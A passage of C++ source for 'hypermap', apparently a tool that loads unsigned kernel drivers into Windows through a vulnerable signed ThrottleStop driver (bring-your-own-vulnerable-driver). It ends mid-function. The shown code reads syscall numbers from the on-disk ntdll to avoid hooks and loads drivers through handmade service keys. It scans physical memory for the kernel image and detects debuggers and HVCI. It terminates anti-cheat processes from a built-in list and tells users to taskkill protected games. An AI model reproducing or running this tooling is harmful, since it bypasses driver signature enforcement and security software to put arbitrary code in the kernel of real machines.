// hypermap.cpp
// maps a .sys into kernel pool thru throttlestop byovd. tested on win10 19045
// (nt 10.0.19041.6456), hvci has to be off.
#define _WIN32_WINNT 0x0A00
#define NOMINMAX
#include <windows.h>
#include <winternl.h>
#include <psapi.h>
#include <tlhelp32.h>
#include <shellapi.h>
#include <intrin.h>
#include <stdint.h>
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <io.h>
#include <string.h>
#include <wchar.h>
#include <string>
#include <vector>
#include <cwctype>
#include <algorithm>
#pragma comment(lib, "shell32.lib")

#include "loader_abi.h"
#include "stub_blobs.h"
#include "drv_blob.h"
#include "physmem.h"

extern "C" NTSTATUS NTAPI NtLoadDriver(PUNICODE_STRING);
extern "C" NTSTATUS NTAPI NtUnloadDriver(PUNICODE_STRING);

struct pefile {
    uint8_t* data = nullptr;
    size_t size = 0;
    ~pefile() { delete[] data; }

    bool load(const char* path) {
        HANDLE f = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
        if (f == INVALID_HANDLE_VALUE) return false;
        DWORD n = GetFileSize(f, nullptr), rd = 0;
        data = new uint8_t[n ? n : 1];
        bool ok = n >= 0x200 && ReadFile(f, data, n, &rd, nullptr) && rd == n;
        CloseHandle(f);
        if (!ok) { delete[] data; data = nullptr; return false; }
        size = n;
        return true;
    }
    uint32_t lfanew() const { return *(uint32_t*)(data + 0x3C); }
    uint8_t* opt() const { return data + lfanew() + 0x18; }
    uint32_t size_of_image() const { return *(uint32_t*)(opt() + 0x38); }
    uint32_t timestamp() const { return *(uint32_t*)(data + lfanew() + 8); }
    uint16_t num_sections() const { return *(uint16_t*)(data + lfanew() + 6); }
    uint8_t* sections() const { return opt() + *(uint16_t*)(data + lfanew() + 0x14); }

    uint32_t rva_to_off(uint32_t rva) const {
        for (int i = 0; i < num_sections(); i++) {
            uint8_t* s = sections() + i * 40;
            uint32_t va = *(uint32_t*)(s + 12), vsz = *(uint32_t*)(s + 8);
            uint32_t rsz = *(uint32_t*)(s + 16), rp = *(uint32_t*)(s + 20);
            if (rva >= va && rva < va + (vsz > rsz ? vsz : rsz)) return rp + (rva - va);
        }
        return rva;
    }
    uint32_t off_to_rva(uint32_t off) const {
        for (int i = 0; i < num_sections(); i++) {
            uint8_t* s = sections() + i * 40;
            uint32_t va = *(uint32_t*)(s + 12), rsz = *(uint32_t*)(s + 16), rp = *(uint32_t*)(s + 20);
            if (off >= rp && off < rp + rsz) return va + (off - rp);
        }
        return off;
    }
    uint32_t export_rva_by_name(const char* name) const {
        uint32_t exp_rva = *(uint32_t*)(opt() + 0x70);
        if (!exp_rva || exp_rva >= size) return 0;
        uint8_t* exp = data + rva_to_off(exp_rva);
        uint32_t n = *(uint32_t*)(exp + 0x18);
        uint8_t* names = data + rva_to_off(*(uint32_t*)(exp + 0x20));
        uint8_t* ords = data + rva_to_off(*(uint32_t*)(exp + 0x24));
        uint8_t* funcs = data + rva_to_off(*(uint32_t*)(exp + 0x1C));
        for (uint32_t i = 0; i < n; i++) {
            uint32_t nr = *(uint32_t*)(names + i * 4);
            if (nr >= size) continue;
            if (strcmp((const char*)(data + rva_to_off(nr)), name) != 0) continue;
            uint16_t o = *(uint16_t*)(ords + i * 2);
            return *(uint32_t*)(funcs + o * 4);
        }
        return 0;
    }

    // raw section data access for pattern scanning / byte compares
    struct sec_info { char name[9]; uint32_t vsz, va, rsz, rp, chars; };
    std::vector<sec_info> section_list() const {
        std::vector<sec_info> out;
        for (int i = 0; i < num_sections(); i++) {
            uint8_t* s = sections() + i * 40;
            sec_info si{};
            memcpy(si.name, s, 8);
            si.vsz = *(uint32_t*)(s + 8);
            si.va = *(uint32_t*)(s + 12);
            si.rsz = *(uint32_t*)(s + 16);
            si.rp = *(uint32_t*)(s + 20);
            si.chars = *(uint32_t*)(s + 36);
            if (si.rsz && (uint64_t)si.rp + si.rsz <= size) out.push_back(si);
        }
        return out;
    }
    bool section_bounds(const char* name, uint32_t* va, uint32_t* vsz, uint32_t* rp, uint32_t* rsz) const {
        for (int i = 0; i < num_sections(); i++) {
            uint8_t* s = sections() + i * 40;
            char nm[9] = {};
            memcpy(nm, s, 8);
            if (strncmp(nm, name, 8) != 0) continue;
            if (va) *va = *(uint32_t*)(s + 12);
            if (vsz) *vsz = *(uint32_t*)(s + 8);
            if (rp) *rp = *(uint32_t*)(s + 20);
            if (rsz) *rsz = *(uint32_t*)(s + 16);
            return true;
        }
        return false;
    }
    // read n bytes from the file image at RVA; false if outside any section raw data
    bool rva_read(uint32_t rva, void* out, uint32_t n) const {
        for (int i = 0; i < num_sections(); i++) {
            uint8_t* s = sections() + i * 40;
            uint32_t va = *(uint32_t*)(s + 12), rsz = *(uint32_t*)(s + 16), rp = *(uint32_t*)(s + 20);
            if (rsz && rva >= va && (uint64_t)rva + n <= (uint64_t)va + rsz) {
                uint64_t off = (uint64_t)rp + (rva - va);
                if (off + n > size) return false;
                memcpy(out, data + off, n);
                return true;
            }
        }
        return false;
    }
};

static uint32_t syscall_stub_no(const uint8_t* fn) {
    if (fn && fn[0] == 0x4C && fn[1] == 0x8B && fn[2] == 0xD1 && fn[3] == 0xB8)
        return *(const uint32_t*)(fn + 4);
    return 0;
}

static uint32_t sysno_disk(const char* name) {
    // fallback for hooked/in-memory ntdll stubs: read the syscall number from disk ntdll.dll
    char sysdir[MAX_PATH] = {}, path[MAX_PATH * 2] = {};
    GetSystemDirectoryA(sysdir, MAX_PATH);
    _snprintf_s(path, sizeof(path), _TRUNCATE, "%s\\ntdll.dll", sysdir);
    pefile pe;
    if (!pe.load(path)) return 0;
    uint32_t rva = pe.export_rva_by_name(name);
    if (!rva) return 0;
    uint8_t code[16] = {};
    if (!pe.rva_read(rva, code, sizeof(code))) return 0;
    return syscall_stub_no(code);
}

static uint32_t sysno(const char* name) {
    uint8_t* fn = (uint8_t*)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), name);
    uint32_t n = syscall_stub_no(fn);
    if (n) return n;
    return sysno_disk(name);
}

static const uint64_t KVA_MIN = 0xFFFF800000000000ULL;
static const uint64_t KVA_MAX = 0xFFFFFFFFFFFF0000ULL;
static bool is_kva(uint64_t p) { return p >= KVA_MIN && p < KVA_MAX; }

static uint64_t nt_phys_base(pm::physmem& pm, uint64_t ram_max) {
    char sysdir[MAX_PATH], ntpath[MAX_PATH];
    GetSystemDirectoryA(sysdir, MAX_PATH);
    snprintf(ntpath, MAX_PATH, "%s\\ntoskrnl.exe", sysdir);
    HANDLE f = CreateFileA(ntpath, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
    if (f == INVALID_HANDLE_VALUE) return 0;
    uint8_t fh[0x400];
    DWORD rd = 0;
    bool ok = ReadFile(f, fh, sizeof(fh), &rd, nullptr) && rd == sizeof(fh);
    CloseHandle(f);
    if (!ok) return 0;
    uint32_t lf0 = *(uint32_t*)(fh + 0x3C);
    if (lf0 > sizeof(fh) - 0x20) return 0;
    uint32_t disk_ts = *(uint32_t*)(fh + lf0 + 8);
    auto scan = [&](uint64_t step, uint64_t start) -> uint64_t {
        if (ram_max <= start) return 0;
        for (uint64_t pa = start; pa + 0x1000 < ram_max; pa += step) {
            if (pm.read<uint16_t>(pa) != 0x5A4D) continue;
            uint32_t lf = pm.read<uint32_t>(pa + 0x3C);
            if (lf > 0x200 || pm.read<uint32_t>(pa + lf) != 0x00004550) continue;
            if (pm.read<uint32_t>(pa + lf + 8) == disk_ts) return pa;
        }
        return 0;
    };
    uint64_t pa = scan(0x200000, 0x200000);
    if (!pa) pa = scan(0x100000, 0x100000);
    return pa;
}

// creates the svc key manually so we dont need sc.exe
static bool svc_create(const wchar_t* name, const wchar_t* path) {
    wchar_t key[512], img[600];
    swprintf_s(key, 512, L"SYSTEM\\CurrentControlSet\\Services\\%ls", name);
    swprintf_s(img, 600, L"\\??\\%ls", path);
    HKEY h;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, key, 0, nullptr, 0, KEY_ALL_ACCESS, nullptr, &h, nullptr) != ERROR_SUCCESS)
        return false;
    DWORD type = 1, start = 3, err = 1;
    RegSetValueExW(h, L"Type", 0, REG_DWORD, (BYTE*)&type, 4);
    RegSetValueExW(h, L"Start", 0, REG_DWORD, (BYTE*)&start, 4);
    RegSetValueExW(h, L"ErrorControl", 0, REG_DWORD, (BYTE*)&err, 4);
    RegSetValueExW(h, L"ImagePath", 0, REG_EXPAND_SZ, (BYTE*)img, (DWORD)(wcslen(img) + 1) * 2);
    RegCloseKey(h);
    return true;
}

static NTSTATUS svc_load(const wchar_t* name) {
    wchar_t svc[512];
    swprintf_s(svc, 512, L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%ls", name);
    UNICODE_STRING u;
    RtlInitUnicodeString(&u, svc);
    return NtLoadDriver(&u);
}

static void svc_unload(const wchar_t* name) {
    wchar_t svc[512], key[512];
    swprintf_s(svc, 512, L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%ls", name);
    UNICODE_STRING u;
    RtlInitUnicodeString(&u, svc);
    NtUnloadDriver(&u);
    swprintf_s(key, 512, L"SYSTEM\\CurrentControlSet\\Services\\%ls", name);
    RegDeleteTreeW(HKEY_LOCAL_MACHINE, key);
}

// logs, flush every line becuase bsods eat cached writes

static FILE* g_log = nullptr;

static void emit(const char* tag, const char* fmt, ...) {
    char body[1800];
    va_list ap;
    va_start(ap, fmt);
    _vsnprintf_s(body, sizeof(body), _TRUNCATE, fmt, ap);
    va_end(ap);
    SYSTEMTIME st;
    GetLocalTime(&st);
    char line[2048];
    _snprintf_s(line, sizeof(line), _TRUNCATE,
                "[%02u:%02u:%02u.%03u] %s %s\n",
                st.wHour, st.wMinute, st.wSecond, st.wMilliseconds, tag, body);
    fputs(line, stdout);
    fflush(stdout);
    if (g_log) {
        fputs(line, g_log);
        fflush(g_log);
        FlushFileBuffers((HANDLE)_get_osfhandle(_fileno(g_log)));
    }
}
#define LOG(...)  emit("[*]", __VA_ARGS__)
#define OK(...)   emit("[+]", __VA_ARGS__)
#define ERR(...)  emit("[-]", __VA_ARGS__)
#define WARN(...) emit("[!]", __VA_ARGS__)
#define DBG(...)  emit("[dbg]", __VA_ARGS__)

static std::string to_str(const std::wstring& w) {
    if (w.empty()) return std::string();
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    std::string s(n, '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), &s[0], n, nullptr, nullptr);
    return s;
}

static std::wstring lcw(const std::wstring& s) {
    std::wstring r = s;
    for (auto& c : r) c = (wchar_t)towlower(c);
    return r;
}

static bool arg_is(const std::wstring& a, const wchar_t* b) {
    return lcw(a) == lcw(std::wstring(b));
}

static std::vector<std::string> g_notes;

static void hint(const std::string& h) {
    if (h.empty()) return;
    for (const auto& x : g_notes) if (x == h) return;
    g_notes.push_back(h);
}

static void block(std::vector<std::string>& blockers, const std::string& text, const std::string& fix) {
    blockers.push_back(text);
    hint(fix);
}

static void finish(int code) {
    if (!g_notes.empty()) {
        emit("[!]", "================ WHAT TO DO ================");
        int n = 1;
        for (const auto& h : g_notes)
            emit("[!]", "  %d) %s", n++, h.c_str());
        emit("[!]", "============================================");
    }
    if (g_log) {
        emit("[*]", "exit code %d", code);
        fclose(g_log);
        g_log = nullptr;
    }
    printf("\nPress Enter to close...");
    fflush(stdout);
    int c;
    while ((c = getchar()) != EOF && c != '\n') {}
    exit(code);
}


static bool enable_priv(const wchar_t* name) {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return false;
    LUID luid{};
    bool ok = LookupPrivilegeValueW(nullptr, name, &luid) != 0;
    if (ok) {
        TOKEN_PRIVILEGES tp{};
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), nullptr, nullptr) != 0 &&
             GetLastError() == ERROR_SUCCESS;
    }
    CloseHandle(tok);
    return ok;
}

static bool elevated() {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    TOKEN_ELEVATION elev{};
    DWORD len = 0;
    BOOL ok = GetTokenInformation(tok, TokenElevation, &elev, sizeof(elev), &len);
    CloseHandle(tok);
    return ok && elev.TokenIsElevated != 0;
}

static bool run_elevated(int argc, wchar_t** argv) {
    wchar_t exe[MAX_PATH] = {};
    if (!GetModuleFileNameW(nullptr, exe, MAX_PATH)) {
        ERR("GetModuleFileNameW failed err=%lu", (unsigned long)GetLastError());
        return false;
    }
    std::wstring params;
    for(int i=1; i<argc; i++) {
        if (i > 1) params += L' ';
        params += L'"';
        params += argv[i];
        params += L'"';
    }
    wchar_t cwd[MAX_PATH] = {};
    GetCurrentDirectoryW(MAX_PATH, cwd);
    INT_PTR r = (INT_PTR)ShellExecuteW(nullptr, L"runas", exe,
                                       params.empty() ? nullptr : params.c_str(),
                                       cwd[0] ? cwd : nullptr, SW_SHOWNORMAL);
    if (r > 32) return true;
    ERR("ShellExecuteW(runas) failed code=%lld (GetLastError=%lu) - UAC declined or elevation blocked",
        (long long)r, (unsigned long)GetLastError());
    return false;
}

static const char* stat_str(uint32_t s) {
    switch (s) {
        case 0x00000000: return "STATUS_SUCCESS";
        case 0xC0000001: return "STATUS_UNSUCCESSFUL";
        case 0xC000000D: return "STATUS_INVALID_PARAMETER";
        case 0xC0000022: return "STATUS_ACCESS_DENIED";
        case 0xC0000034: return "STATUS_OBJECT_NAME_NOT_FOUND";
        case 0xC0000035: return "STATUS_OBJECT_NAME_COLLISION";
        case 0xC000009A: return "STATUS_INSUFFICIENT_RESOURCES";
        case 0xC000010E: return "STATUS_OBJECT_NAME_EXISTS";
        case 0xC0000428: return "STATUS_INVALID_IMAGE_HASH";
        case 0xC0000365: return "STATUS_NOT_SUPPORTED";
        case 0xC000000E: return "STATUS_NO_SUCH_DEVICE";
        case 0xC0000043: return "STATUS_SHARING_VIOLATION";
        case 0x00000103: return "STATUS_PENDING";
        default: return "NTSTATUS";
    }
}


struct opts {
    std::wstring driver_path;
    bool force = false;
    bool allow_debug = false;
    bool help = false;
    bool check = false;
};

static void print_usage() {
    printf("hypermap - unsigned kernel driver mapper\n\n");
    printf("Usage: hypermap.exe <driver.sys> [--force] [--allow-debug] [--check]\n\n");
    printf("  <driver.sys>      PE64 driver to map into kernel memory (drag & drop works)\n");
    printf("  --force, -f       continue even if HVCI or anti-cheat blockers are detected\n");
    printf("  --allow-debug, -d continue even if a debugger is attached\n");
    printf("  --check, -c       validate + stage the driver and print diagnostics, then exit (no kernel changes)\n");
    printf("  --help, -h        show this help\n");
}

static void parse_args(int argc, wchar_t** argv, opts& opt) {
    for(int i=1; i<argc; i++) {
        std::wstring a = argv[i];
        if (arg_is(a, L"--force") || arg_is(a, L"-f")) opt.force = true;
        else if (arg_is(a, L"--allow-debug") || arg_is(a, L"-d")) opt.allow_debug = true;
        else if (arg_is(a, L"--check") || arg_is(a, L"-c")) opt.check = true;
        else if (arg_is(a, L"--help") || arg_is(a, L"-h") || arg_is(a, L"/?")) opt.help = true;
        else if (opt.driver_path.empty()) opt.driver_path = a;
        else WARN("ignoring extra argument: %ls", argv[i]);
    }
}


static std::vector<std::string> check_debugger() {
    std::vector<std::string> hits;
    char buf[192];

    if (IsDebuggerPresent()) hits.push_back("IsDebuggerPresent() != 0");

    BOOL remote = FALSE;
    if (CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote) && remote)
        hits.push_back("CheckRemoteDebuggerPresent() == TRUE");

    uint8_t* peb = reinterpret_cast<uint8_t*>(__readgsqword(0x60));
    if (peb) {
        if (peb[0x02] != 0) hits.push_back("PEB->BeingDebugged != 0");
        uint32_t nfg = *reinterpret_cast<uint32_t*>(peb + 0xBC);
        if (nfg & 0x70) {
            _snprintf_s(buf, sizeof(buf), _TRUNCATE, "PEB->NtGlobalFlag = 0x%08X (heap debug flags)", nfg);
            hits.push_back(buf);
        }
    } else {
        WARN("could not read PEB via gs:[0x60]");
    }

    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    auto qip = reinterpret_cast<NTSTATUS (NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG)>(
        ntdll ? GetProcAddress(ntdll, "NtQueryInformationProcess") : nullptr);
    if (qip) {
        ULONG_PTR port = 0;
        ULONG retlen = 0;
        NTSTATUS st = qip(GetCurrentProcess(), 0x07 /*ProcessDebugPort*/, &port, sizeof(port), &retlen);
        if (st >= 0 && port != 0) hits.push_back("NtQueryInformationProcess(ProcessDebugPort) != 0");

        HANDLE dbg_obj = nullptr;
        st = qip(GetCurrentProcess(), 0x1E /*ProcessDebugObjectHandle*/, &dbg_obj, sizeof(dbg_obj), &retlen);
        if (st >= 0 && dbg_obj != nullptr) hits.push_back("NtQueryInformationProcess(ProcessDebugObjectHandle) != NULL");

        ULONG dflags = 0xFFFFFFFF;
        st = qip(GetCurrentProcess(), 0x1F /*ProcessDebugFlags*/, &dflags, sizeof(dflags), &retlen);
        if (st >= 0 && dflags == 0) hits.push_back("NtQueryInformationProcess(ProcessDebugFlags) == 0");
    } else {
        WARN("NtQueryInformationProcess unavailable");
    }

    HANDLE th = OpenThread(THREAD_GET_CONTEXT | THREAD_QUERY_INFORMATION, FALSE, GetCurrentThreadId());
    if (th) {
        CONTEXT ctx;
        memset(&ctx, 0, sizeof(ctx));
        ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
        if (GetThreadContext(th, &ctx)) {
            if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3 || ctx.Dr7) {
                _snprintf_s(buf, sizeof(buf), _TRUNCATE,
                            "hardware breakpoints: Dr0=%llx Dr1=%llx Dr2=%llx Dr3=%llx Dr7=%llx",
                            (unsigned long long)ctx.Dr0, (unsigned long long)ctx.Dr1,
                            (unsigned long long)ctx.Dr2, (unsigned long long)ctx.Dr3,
                            (unsigned long long)ctx.Dr7);
                hits.push_back(buf);
            }
        }
        CloseHandle(th);
    }
    return hits;
}

static bool check_hvci() {
    bool enabled_out = false;
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    auto qsi = reinterpret_cast<NTSTATUS (NTAPI*)(ULONG, PVOID, ULONG, PULONG)>(
        ntdll ? GetProcAddress(ntdll, "NtQuerySystemInformation") : nullptr);
    struct SCI { ULONG Length; ULONG CodeIntegrityOptions; } sci{};
    sci.Length = sizeof(sci);
    if (qsi) {
        NTSTATUS st = qsi(103 /*SystemCodeIntegrityInformation*/, &sci, sizeof(sci), nullptr);
        if (st >= 0) {
            // 0x400 hvci, 0x1000 strict, 0x800 audit
            if (sci.CodeIntegrityOptions & (0x400 | 0x1000)) enabled_out = true;
            LOG("code integrity options = 0x%08X (enabled=%d test=%d hvci=%d hvci_strict=%d hvci_audit=%d)",
                sci.CodeIntegrityOptions,
                (sci.CodeIntegrityOptions & 0x1) ? 1 : 0,
                (sci.CodeIntegrityOptions & 0x2) ? 1 : 0,
                (sci.CodeIntegrityOptions & 0x400) ? 1 : 0,
                (sci.CodeIntegrityOptions & 0x1000) ? 1 : 0,
                (sci.CodeIntegrityOptions & 0x800) ? 1 : 0);
        } else {
            WARN("NtQuerySystemInformation(SystemCodeIntegrityInformation) failed: 0x%08X", (uint32_t)st);
        }
    }
    DWORD reg = 0, rsz = sizeof(reg);
    LONG r = RegGetValueW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity",
        L"Enabled", RRF_RT_REG_DWORD, nullptr, &reg, &rsz);
    if (r == ERROR_SUCCESS) {
        LOG("HVCI registry Enabled = %lu", (unsigned long)reg);
        if (reg == 1) enabled_out = true;
    } else {
        LOG("HVCI registry value not present (err=%ld)", r);
    }
    return enabled_out;
}

// ac / blocker scan, seperate pass before anything touches ring0

struct ac_proc { const wchar_t* name; const wchar_t* label; };
static const ac_proc ac_procs[] = {
    { L"vgc.exe",               L"Riot Vanguard" },
    { L"vgtray.exe",            L"Riot Vanguard tray" },
    { L"easyanticheat.exe",     L"Easy Anti-Cheat" },
    { L"easyanticheat_eos.exe", L"Easy Anti-Cheat (EOS)" },
    { L"easyanticheat_eac.exe", L"Easy Anti-Cheat" },
    { L"beservice.exe",         L"BattlEye" },
    { L"beservice_x64.exe",     L"BattlEye" },
    { L"battleye.exe",          L"BattlEye" },
    { L"faceit.exe",            L"FACEIT" },
    { L"faceitservice.exe",     L"FACEIT AC" },
    { L"esea.exe",              L"ESEA" },
    { L"eseacli.exe",           L"ESEA client" },
    { L"gameguard.des",         L"nProtect GameGuard" },
    { L"gamemon.des",           L"nProtect GameGuard" },
    { L"npgmup.des",            L"nProtect update" },
    { L"guard64.exe",           L"nProtect GameGuard" },
    { L"xigncode3.exe",         L"XIGNCODE3" },
    { L"xigncode.exe",          L"XIGNCODE3" },
    { L"xhunter1.exe",          L"XIGNCODE" },
    { L"pnkbstrb.exe",          L"PunkBuster" },
    { L"pnkbstra.exe",          L"PunkBuster" },
    { L"ace-guard-client.exe",  L"AntiCheatExpert" },
    { L"ace-guard-service.exe", L"AntiCheatExpert" },
    { L"ace-guard.exe",         L"AntiCheatExpert" },
    { L"anticheatexpert.exe",   L"AntiCheatExpert" },
};

struct svc_name { const wchar_t* name; const wchar_t* label; };
static const svc_name ac_svcs[] = {
    { L"vgc",                  L"Riot Vanguard" },
    { L"vgk",                  L"Riot Vanguard" },
    { L"EasyAntiCheat",        L"Easy Anti-Cheat" },
    { L"EasyAntiCheatEOS",     L"Easy Anti-Cheat EOS" },
    { L"EasyAntiCheat_EOS",    L"Easy Anti-Cheat EOS" },
    { L"BEService",            L"BattlEye" },
    { L"BEService_x64",        L"BattlEye" },
    { L"BattlEye Service",     L"BattlEye" },
    { L"FACEIT",               L"FACEIT AC" },
    { L"ESEADriver2",          L"ESEA" },
    { L"ESEADriver",           L"ESEA" },
    { L"GameGuard",            L"nProtect GameGuard" },
    { L"xigncode",             L"XIGNCODE3" },
    { L"PnkBstrK",             L"PunkBuster" },
    { L"AntiCheatExpert Protection", L"AntiCheatExpert" },
    { L"AntiCheatExpert Service",    L"AntiCheatExpert" },
};

static const wchar_t* ac_kw[] = {
    L"vanguard", L"easy anti-cheat", L"easyanticheat", L"battleye", L"faceit",
    L"gameguard", L"nprotect", L"xigncode", L"xhunter", L"punkbuster",
    L"anti-cheat expert", L"anticheatexpert", L"ace-guard", L"esea"
};

static const wchar_t* ac_drvs[] = {
    L"vgk.sys", L"easyanticheat.sys", L"easyanticheat_eos.sys", L"easyanticheat_eac.sys",
    L"bedaisy.sys", L"faceitac.sys", L"eseadriver2.sys", L"eseadriver.sys",
    L"gameguard.sys", L"gamemon.sys", L"xhunter1.sys", L"pnkbstrk.sys",
    L"ace-base.sys", L"ace-game.sys", L"mhyprot.sys", L"mhyprot2.sys"
};

struct game_proc { const wchar_t* name; const wchar_t* label; const wchar_t* fix; };
static const game_proc game_procs[] = {
    { L"fortniteclient-win64-shipping.exe",    L"Fortnite (EAC/EOSSys)",
      L"Close Fortnite: exit the game and Epic Games Launcher, or run: taskkill /F /IM FortniteClient-Win64-Shipping.exe /IM FortniteLauncher.exe  (then rerun hypermap)" },
    { L"fortniteclient-win64-shipping_eac.exe", L"Fortnite EAC build",
      L"Close Fortnite: exit the game and Epic Games Launcher, or taskkill /F /IM FortniteClient-Win64-Shipping_EAC.exe  (then rerun hypermap)" },
    { L"fortniteclient-win64-shipping_be.exe", L"Fortnite BattlEye build",
      L"Close Fortnite: exit the game and Epic Games Launcher, or taskkill /F /IM FortniteClient-Win64-Shipping_BE.exe  (then rerun hypermap)" },
    { L"fortnitelauncher.exe",                 L"Fortnite Launcher",
      L"Close the Fortnite launcher: taskkill /F /IM FortniteLauncher.exe  (then rerun hypermap)" },
    { L"start_protected_game.exe",             L"Easy Anti-Cheat game launcher",
      L"Close the EAC-protected game and its launcher, then rerun hypermap" },
    { L"valorant-win64-shipping.exe",          L"VALORANT (Vanguard)",
      L"Close VALORANT and the Riot Vanguard tray (vgtray.exe), then rerun hypermap (Vanguard kernel driver usually requires a reboot)" },
    { L"valorant.exe",                         L"VALORANT (Vanguard)",
      L"Close VALORANT and Riot Vanguard tray, then rerun hypermap" },
    { L"league of legends.exe",                L"League of Legends (Vanguard)",
      L"Close League of Legends and Riot Vanguard tray, then rerun hypermap" },
    { L"tslgame.exe",                          L"PUBG (BattlEye)",
      L"Close PUBG completely, then rerun hypermap" },
    { L"tslgame_be.exe",                       L"PUBG (BattlEye)",
      L"Close PUBG completely, then rerun hypermap" },
    { L"rainbowsix.exe",                       L"Rainbow Six (BattlEye)",
      L"Close Rainbow Six completely, then rerun hypermap" },
    { L"rainbowsix_dx11.exe",                  L"Rainbow Six (BattlEye)",
      L"Close Rainbow Six completely, then rerun hypermap" },
    { L"rainbowsix_dx12.exe",                  L"Rainbow Six (BattlEye)",
      L"Close Rainbow Six completely, then rerun hypermap" },
    { L"r5apex.exe",                           L"Apex Legends (EAC)",
      L"Close Apex Legends and the EAC launcher, then rerun hypermap" },
    { L"r5apex_dx12.exe",                      L"Apex Legends (EAC)",
      L"Close Apex Legends and the EAC launcher, then rerun hypermap" },
    { L"rustclient.exe",                       L"Rust (EAC)",
      L"Close Rust completely, then rerun hypermap" },
    { L"destiny2.exe",                         L"Destiny 2 (BattlEye)",
      L"Close Destiny 2 completely, then rerun hypermap" },
    { L"escapefromtarkov.exe",                 L"Escape from Tarkov (BattlEye)",
      L"Close Escape from Tarkov completely, then rerun hypermap" },
    { L"dayz_x64.exe",                         L"DayZ (BattlEye)",
      L"Close DayZ completely, then rerun hypermap" },
    { L"arma3_x64.exe",                        L"Arma 3 (BattlEye)",
      L"Close Arma 3 completely, then rerun hypermap" },
    { L"haloinfinite.exe",                     L"Halo Infinite (EAC)",
      L"Close Halo Infinite completely, then rerun hypermap" },
};

struct proc_t { std::wstring name; DWORD pid; };

static std::vector<proc_t> proc_list() {
    std::vector<proc_t> out;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return out;
    PROCESSENTRY32W pe{}; pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do { out.push_back({ pe.szExeFile, pe.th32ProcessID }); } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return out;
}

static void check_games(std::vector<std::string>& blockers) {
    for (const auto& p : proc_list()) {
        std::wstring ln = lcw(p.name);
        for (const auto& g : game_procs) {
            if (ln != g.name) continue;
            LOG("game process running: %ls (pid %lu) [%ls]", p.name.c_str(), (unsigned long)p.pid, g.label);
            std::string b = "game process " + to_str(p.name) + " (pid " + std::to_string((unsigned long)p.pid) +
                            ") is running [" + to_str(std::wstring(g.label)) + "]";
            block(blockers, b, to_str(std::wstring(g.fix)));
            break;
        }
    }
}

static void kill_ac_procs(std::vector<std::string>& blockers) {
    auto procs = proc_list();
    LOG("process snapshot: %zu processes", procs.size());
    for (const auto& p : procs) {
        std::wstring lp = lcw(p.name);
        const ac_proc* hit = nullptr;
        for (const auto& e : ac_procs)
            if (lp == lcw(std::wstring(e.name))) { hit = &e; break; }
        if (!hit) continue;
        LOG("anti-cheat process: %ls (pid %lu) [%ls]", p.name.c_str(), (unsigned long)p.pid, hit->label);
        HANDLE h = OpenProcess(PROCESS_TERMINATE | PROCESS_QUERY_LIMITED_INFORMATION | SYNCHRONIZE, FALSE, p.pid);
        if (!h) { ERR("OpenProcess(%ls) failed err=%lu", p.name.c_str(), (unsigned long)GetLastError()); continue; }
        BOOL ok = TerminateProcess(h, 1);
        DWORD e = GetLastError();
        WaitForSingleObject(h, 2000);
        CloseHandle(h);
        if (ok) OK("terminated %ls (pid %lu)", p.name.c_str(), (unsigned long)p.pid);
        else ERR("TerminateProcess(%ls) failed err=%lu", p.name.c_str(), (unsigned long)e);
    }
    auto after = proc_list();
    for (const auto& e : ac_procs) {
        std::wstring ln = lcw(std::wstring(e.name));
        for (const auto& p : after) {
            if (lcw(p.name) != ln) continue;
            block(blockers,
                "process " + to_str(e.name) + " (" + to_str(std::wstring(e.label)) + ") still running",
                "Anti-cheat process " + to_str(e.name) + " survived termination - taskkill /F /IM " + to_str(e.name) + " and rerun hypermap");
            break;
        }
    }
}

struct svc_rec { std::wstring name; std::wstring display; DWORD state; DWORD type; };
static bool svc_list(std::vector<svc_rec>& out) {
    out.clear();
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT | SC_MANAGER_ENUMERATE_SERVICE);
    if (!scm) {
        ERR("OpenSCManagerW failed err=%lu", (unsigned long)GetLastError());
        return false;
    }
    std::vector<uint8_t> buf(128 * 1024);
    DWORD resume = 0;
    for (;;) {
        DWORD needed = 0, count = 0;
        BOOL ok = EnumServicesStatusExW(scm, SC_ENUM_PROCESS_INFO,
            SERVICE_WIN32 | SERVICE_DRIVER, SERVICE_STATE_ALL,
            buf.data(), (DWORD)buf.size(), &needed, &count, &resume, nullptr);
        if (!ok) {
            if(GetLastError() == ERROR_MORE_DATA) { buf.resize(std::max<size_t>(needed, buf.size())); resume = 0; continue; }
            ERR("EnumServicesStatusExW failed err=%lu", (unsigned long)GetLastError());
            break;
        }
        auto* items = reinterpret_cast<LPENUM_SERVICE_STATUS_PROCESSW>(buf.data());
        for (DWORD i = 0; i < count; i++) {
            svc_rec s;
